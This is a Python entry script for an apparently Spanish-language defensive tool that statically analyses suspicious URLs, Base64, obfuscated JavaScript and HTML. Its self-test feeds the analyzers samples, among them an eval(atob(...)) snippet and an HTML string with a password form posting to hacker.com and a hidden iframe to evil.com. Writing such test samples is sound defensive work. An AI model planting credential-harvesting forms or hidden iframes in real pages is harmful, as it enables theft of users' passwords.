import sys
from core.ui import print_banner, prompt, clear_screen, print_warning
from modules import url_analyzer, b64_decoder, web_decoder, file_analyzer, html_analyzer
from rich.console import Console

console = Console()

def show_disclaimer():
    clear_screen()
    print_banner()
    console.print("\n[bold red]*** DESCARGO ÉTICO ***[/bold red]")
    console.print("Este software es para [bold]uso defensivo y análisis de seguridad estático[/bold].")
    console.print("Ninguna URL será abierta automáticamente y ningún código será ejecutado.")
    console.print("NO debe ser utilizado para actividades maliciosas.\n")
    console.print("Presione ENTER para continuar...")
    input()

def show_menu():
    console.print("\n[bold green]Menú Principal[/bold green]")
    console.print("[1] Analizar URL sospechosa")
    console.print("[2] Decodificador Base64")
    console.print("[3] Decodificador de Código Web Ofuscado")
    console.print("[4] Análisis de Archivos (Scripts/TXT)")
    console.print("[5] Análisis Estático de Código HTML")
    console.print("[6] Análisis Integral SOC/DFIR (Correlación Maestra)")
    console.print("[7] Ejecutar Pruebas Base (Self-Test)")
    console.print("[8] Limpiar Pantalla")
    console.print("[9] Salir")
    
def self_test():
    console.print("\n[bold cyan]--- Iniciando Pruebas Integradas ---[/bold cyan]")
    # URL Test
    console.print("[bold green]Prueba 1: URL Phishing Clásica[/bold green]")
    test_url = "hxxp://secure-login-paypal-update[.]com[.]xn--ng-g6b[.]bit[.]ly/auth?user=123"
    url_analyzer.run(test_url)
    
    # B64 Test
    console.print("\n[bold green]Prueba 2: Base64 Decodificación[/bold green]")
    test_b64 = "U2FsdWRvcyBkZXNkZSAyMDI2IF9GYWNlYm9va18gTnV0TWVkaXY="
    b64_decoder.run(test_b64)
    
    # Obfuscated Test
    console.print("\n[bold green]Prueba 3: JavaScript Ofuscado[/bold green]")
    test_js = "eval(atob('ZG9jdW1lbnQud3JpdGUoIjxoMSZndDsoSGFja2VkKTwvaDEmZ3Q7Iik='))"
    web_decoder.run(test_js)
    
    # HTML Test
    console.print("\n[bold green]Prueba 4: HTML Sospechoso[/bold green]")
    from core.engine import RiskEngine
    test_engine = RiskEngine()
    test_html = "<html><body><form action='http://hacker.com/log.php'>Password: <input type='password'></form><iframe src='http://evil.com' style='display: none'></iframe></body></html>"
    res_html = test_engine.analyze_html(test_html, "Self-Test String")
    console.print(f"Resultado HTML => Score: {res_html['score']}, Nivel: {res_html['level']}")
    
    console.print("\n[bold cyan]--- Fin de Pruebas ---[/bold cyan]")

def main():
    show_disclaimer()
    while True:
        try:
            clear_screen()
            print_banner()
            show_menu()
            
            option = prompt().strip()
            
            if option == '1':
                url_analyzer.run()
                input("\nPresione ENTER para continuar...")
            elif option == '2':
                b64_decoder.run()
                input("\nPresione ENTER para continuar...")
            elif option == '3':
                web_decoder.run()
                input("\nPresione ENTER para continuar...")
            elif option == '4':
                file_analyzer.run()
                input("\nPresione ENTER para continuar...")
            elif option == '5':
                html_analyzer.run()
                input("\nPresione ENTER para continuar...")
            elif option == '6':
                print_banner()
                console.print("\n[bold magenta]--- Análisis Integral SOC/DFIR ---[/bold magenta]")
                console.print("Ingrese la URL o IP a analizar de forma pasiva:")
                target = prompt().strip()
                if target:
                    from core.correlator import run_soc_dfir_analysis
                    run_soc_dfir_analysis(target)
                input("\nPresione ENTER para continuar...")
            elif option == '7':
                self_test()
                input("\nPresione ENTER para continuar...")
            elif option == '8':
                clear_screen()
            elif option == '9':
                console.print("\n[bold green]Saliendo... ¡Mantente seguro![/bold green]")
                sys.exit(0)
            else:
                print_warning("Opción no válida.")
                input("\nPresione ENTER para continuar...")
                
        except KeyboardInterrupt:
            console.print("\n[bold green]Saliendo... ¡Mantente seguro![/bold green]")
            sys.exit(0)
        except Exception as e:
            print_warning(f"Se produjo un error no manejado: {str(e)}")
            input("\nPresione ENTER para continuar...")

if __name__ == "__main__":
    main()
